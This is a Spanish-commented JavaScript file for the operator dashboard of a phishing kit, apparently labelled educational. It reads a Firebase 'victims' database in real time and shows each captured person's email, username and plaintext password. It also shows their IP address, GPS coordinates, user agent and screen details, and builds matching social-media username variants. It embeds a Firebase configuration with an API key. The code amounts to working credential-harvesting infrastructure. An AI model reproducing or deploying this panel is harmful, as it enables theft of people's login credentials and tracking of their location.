
// CONFIGURACIÓN DE FIREBASE - TU PROYECTO

const firebaseConfig = {
  apiKey: "AIzaSyDOUYkMepA-EY2mmXbgwn4JX7XLc7FX1lc",
  authDomain: "phishing-demo-educativo.firebaseapp.com",
  databaseURL: "https://phishing-demo-educativo-default-rtdb.firebaseio.com/",
  projectId: "phishing-demo-educativo",
  storageBucket: "phishing-demo-educativo.firebasestorage.app",
  messagingSenderId: "351955937109",
  appId: "1:351955937109:web:03b7916c7f71054839b1dc",
  measurementId: "G-JEXTYSW56X"
};

// Inicializar Firebase
firebase.initializeApp(firebaseConfig);
const database = firebase.database();



// INICIALIZACIÓN

document.addEventListener('DOMContentLoaded', function() {
    // Escuchar cambios en tiempo real desde Firebase
    database.ref('victims').on('value', (snapshot) => {
        const victims = [];
        snapshot.forEach((childSnapshot) => {
            victims.push(childSnapshot.val());
        });
        displayVictims(victims);
        addLog('Firebase', 'INFO', `Datos actualizados: ${victims.length} víctimas`);
    });
    
    addLog('Sistema', 'SUCCESS', '✅ Conectado a Firebase - Base de datos en tiempo real');
    addLog('Servidor', 'INFO', 'URL: phishing-demo-educativo-default-rtdb.firebaseio.com');
});


// FUNCIONES DE VISUALIZACIÓN


function displayVictims(victims) {
    const victimsList = document.getElementById('victimsList');
    const victimCount = document.getElementById('victimCount');
    
    victimCount.textContent = victims.length;
    victimsList.innerHTML = '';
    
    if (victims.length === 0) {
        victimsList.innerHTML = `
            <div class="victim-item" style="justify-content: center; color: var(--text-gray); padding: 40px;">
                <i class="fas fa-satellite-dish" style="font-size: 24px; margin-right: 10px;"></i>
                <span>Esperando capturas desde Firebase...</span>
            </div>
        `;
        return;
    }
    
    // Ordenar por fecha (más reciente primero)
    victims.sort((a, b) => b.id - a.id).forEach((victim) => {
        const item = document.createElement('div');
        item.className = 'victim-item';
        item.onclick = () => showVictimDetail(victim);
        
        item.innerHTML = `
            <i class="fas fa-user-circle"></i>
            <div class="victim-info-preview">
                <div class="victim-email">${escapeHtml(victim.email)}</div>
                <div class="victim-time">
                    <i class="fas fa-clock"></i> ${victim.timestamp}
                    ${victim.ip ? `<span style="margin-left: 10px;"><i class="fas fa-network-wired"></i> ${victim.ip}</span>` : ''}
                </div>
            </div>
            <div class="victim-status">
                <i class="fas fa-check-circle"></i> CAPTURADO
            </div>
        `;
        
        victimsList.appendChild(item);
    });
}

function showVictimDetail(victim) {
    document.getElementById('victimsSection').style.display = 'none';
    document.getElementById('detailPanel').style.display = 'block';
    
    // Llenar datos básicos
    document.getElementById('victimId').textContent = victim.id;
    document.getElementById('victimUsername').textContent = escapeHtml(victim.username);
    document.getElementById('victimEmail').textContent = escapeHtml(victim.email);
    document.getElementById('victimPassword').textContent = escapeHtml(victim.password);
    document.getElementById('victimDate').textContent = victim.timestamp;
    document.getElementById('victimIP').textContent = victim.ip || 'Desconocida';
    
    // Ubicación
    if (victim.location && victim.location.lat !== 0) {
        document.getElementById('coordsLat').textContent = victim.location.lat.toFixed(6);
        document.getElementById('coordsLng').textContent = victim.location.lng.toFixed(6);
        document.getElementById('coordsAccuracy').textContent = victim.location.accuracy;
        
        // Mostrar en mapa
        document.getElementById('mapDisplay').innerHTML = `
            <div style="color: #00ff41; font-size: 18px;">
                <i class="fas fa-map-marker-alt"></i> UBICACIÓN CAPTURADA<br><br>
                LAT: ${victim.location.lat.toFixed(6)}<br>
                LNG: ${victim.location.lng.toFixed(6)}<br>
                <span style="color: #00ffff;">Precisión: ${victim.location.accuracy}</span>
            </div>
        `;
    } else {
        document.getElementById('coordsLat').textContent = 'N/A';
        document.getElementById('coordsLng').textContent = 'N/A';
        document.getElementById('coordsAccuracy').textContent = 'No disponible';
        document.getElementById('mapDisplay').innerHTML = `
            <div style="color: #ff8800;">
                <i class="fas fa-exclamation-triangle"></i><br>
                Ubicación no proporcionada<br>
                (Usuario denegó permisos)
            </div>
        `;
    }
    
    // Info del sistema
    document.getElementById('userAgentInfo').textContent = `> User-Agent: ${victim.userAgent?.substring(0, 60) || 'N/A'}...`;
    document.getElementById('browserInfo').textContent = `> Navegador: ${detectBrowser(victim.userAgent)} | Plataforma: ${victim.platform || 'N/A'}`;
    document.getElementById('screenInfo').textContent = `> Pantalla: ${victim.screen || 'N/A'} | Idioma: ${victim.language || 'N/A'}`;
    
    // Actualizar credenciales simuladas
    updateFakeCredentials(victim.username);
    
    addLog('Visualización', 'SUCCESS', `Mostrando detalles de: ${victim.email}`);
}

function updateFakeCredentials(baseUsername) {
    const variants = {
        fbUser: baseUsername + '_fb',
        igUser: baseUsername + '_ig',
        twUser: baseUsername + '_tw',
        tkUser: baseUsername + '_tk',
        tmUser: baseUsername + '_tm',
        waUser: baseUsername + '_wa'
    };
    
    Object.keys(variants).forEach(id => {
        const el = document.getElementById(id);
        if (el) el.textContent = variants[id];
    });
}

function closeDetail() {
    document.getElementById('detailPanel').style.display = 'none';
    document.getElementById('victimsSection').style.display = 'block';
}

function showSection(section) {
    document.querySelectorAll('.sidebar nav a').forEach(a => a.classList.remove('active'));
    event.target.closest('a').classList.add('active');
    
    if (section === 'victims') {
        document.getElementById('victimsSection').style.display = 'block';
        document.getElementById('detailPanel').style.display = 'none';
        document.getElementById('logsSection').style.display = 'none';
    } else if (section === 'logs') {
        document.getElementById('victimsSection').style.display = 'none';
        document.getElementById('detailPanel').style.display = 'none';
        document.getElementById('logsSection').style.display = 'block';
    }
}


// ELIMINAR DATOS


function deleteVictim(victimId) {
    if (confirm('¿Estás seguro de eliminar esta víctima de Firebase?')) {
        database.ref('victims/' + victimId).remove()
            .then(() => {
                addLog('Eliminación', 'SUCCESS', `Víctima ${victimId} eliminada de Firebase`);
                closeDetail();
            })
            .catch((error) => {
                addLog('Error', 'ERROR', `No se pudo eliminar: ${error.message}`);
            });
    }
}

function deleteAllVictims() {
    if (confirm('⚠️ ¿Estás seguro de borrar TODAS las víctimas de Firebase?')) {
        database.ref('victims').remove()
            .then(() => {
                addLog('Eliminación', 'WARNING', 'Todas las víctimas eliminadas de Firebase');
            })
            .catch((error) => {
                addLog('Error', 'ERROR', `Error al eliminar todo: ${error.message}`);
            });
    }
}


// UTILIDADES


function addLog(type, level, message) {
    const logsContainer = document.getElementById('terminalLogs');
    if (!logsContainer) return;
    
    const time = new Date().toLocaleTimeString('es-ES');
    const entry = document.createElement('div');
    entry.className = 'log-entry';
    
    const colors = {
        'INFO': 'var(--cyan)',
        'SUCCESS': 'var(--green)',
        'WARNING': 'var(--yellow)',
        'ERROR': 'var(--red)'
    };
    
    entry.innerHTML = `
        <span class="log-time">[${time}]</span>
        <span class="log-type" style="color: ${colors[level] || 'white'}">${level}</span>
        <span class="log-message">${escapeHtml(message)}</span>
    `;
    
    logsContainer.insertBefore(entry, logsContainer.firstChild);
    
    // Limitar a 50 entradas
    while (logsContainer.children.length > 50) {
        logsContainer.removeChild(logsContainer.lastChild);
    }
}

function detectBrowser(userAgent) {
    if (!userAgent) return 'Desconocido';
    if (userAgent.includes('Chrome')) return 'Google Chrome';
    if (userAgent.includes('Firefox')) return 'Mozilla Firefox';
    if (userAgent.includes('Safari') && !userAgent.includes('Chrome')) return 'Safari';
    if (userAgent.includes('Edge')) return 'Microsoft Edge';
    if (userAgent.includes('Opera')) return 'Opera';
    return 'Otro';
}

function escapeHtml(text) {
    if (!text) return '';
    const div = document.createElement('div');
    div.textContent = text;
    return div.innerHTML;
}

// Reloj
function updateClock() {
    const clock = document.getElementById('clock');
    if (clock) {
        clock.textContent = new Date().toLocaleTimeString('es-ES');
    }
}
setInterval(updateClock, 1000);
updateClock();